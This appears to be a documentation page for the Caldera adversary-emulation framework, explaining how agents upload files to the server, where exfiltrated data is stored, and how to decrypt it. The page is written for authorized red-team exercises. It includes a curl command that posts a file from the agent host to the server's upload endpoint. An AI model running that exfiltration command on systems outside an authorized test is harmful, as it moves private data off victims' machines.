# Exfiltration

After completing an operation a user may want to review the data retrieved from the target system. This data is automatically stored on the Caldera server in a directory specified in [the configuration file](Server-Configuration.md#configuration-file).

## Exfiltrating Files

Some abilities will transfer files from the agent to the Caldera server. This can be done manually with 
```yaml
curl -X POST -F 'data=@/file/path/' --header "X-Request-Id:`hostname`-#{paw}" http://server_ip:8888/file/upload
```
Note: localhost could be rejected in place of the server IP. In this case you will get error 7. You should type out the full IP.
These files are sent from the agent to server_ip/file/upload at which point the server places these files inside the directory specified by the setting `exfil_dir` in the [configuration file](Server-Configuration.md#configuration-file). By default it is set to `/tmp/caldera`.

The `X-Request-Id` header has to name an agent that the server knows, as `<host>-<paw>`. Otherwise the server answers with status 400 and does not keep the file.

While an operation with this agent runs, the file goes into the folder of that operation and replaces an earlier file with the same name from the same agent. At other times, it goes into a new folder, `<host>-<paw>/no_running_operation_<time>`.

## Accessing Exfiltrated Files

The server stores all exfiltrated files inside the directory specified by the setting `exfil_dir` in the [configuration file](Server-Configuration.md#configuration-file). By default it is set to `/tmp/caldera`.

Files can be accessed by pulling them directly from that location when on the server and manually unencrypting the files.

To simplify accessing exfiltrated files from a running caldera server, open the **Exfilled Files** page in the web interface, under "Configuration".

The page lists all files by agent (`<host>-<paw>`) and, below that, by operation. Files that came in while no operation with the agent ran are under `no_running_operation_<time>`. You can select any number of files and download them directly to your machine.

All downloaded files will be unencrypted before passing along as a download.

## Accessing Operations Reports

After the server is shut down the reports from operations are placed inside the folder `reports` of the directory specified by the setting `reports_dir` in the [configuration file](Server-Configuration.md#configuration-file). By default this directory is `/tmp`. The [event logs](Operation-Results.md#automatic-event-log-generation) are in its folder `event_logs` as soon as an operation has ended; they are not encrypted.

## Unencrypting the files
The reports and exfiltrated files are encrypted on the server. To view the file contents the user will have to decrypt the file using `app/utility/file_decryptor.py`. Run this in the Caldera directory, with the path of the file at the end:

```shell
python3 app/utility/file_decryptor.py --config conf/local.yml <input_file>
```

The configuration file has to be the one that the server used when it saved the file: with `--insecure` that is `conf/default.yml`.

The output file will already have the _decrypted tag appended to the end of the file name once the decrypted file is created by the python script.
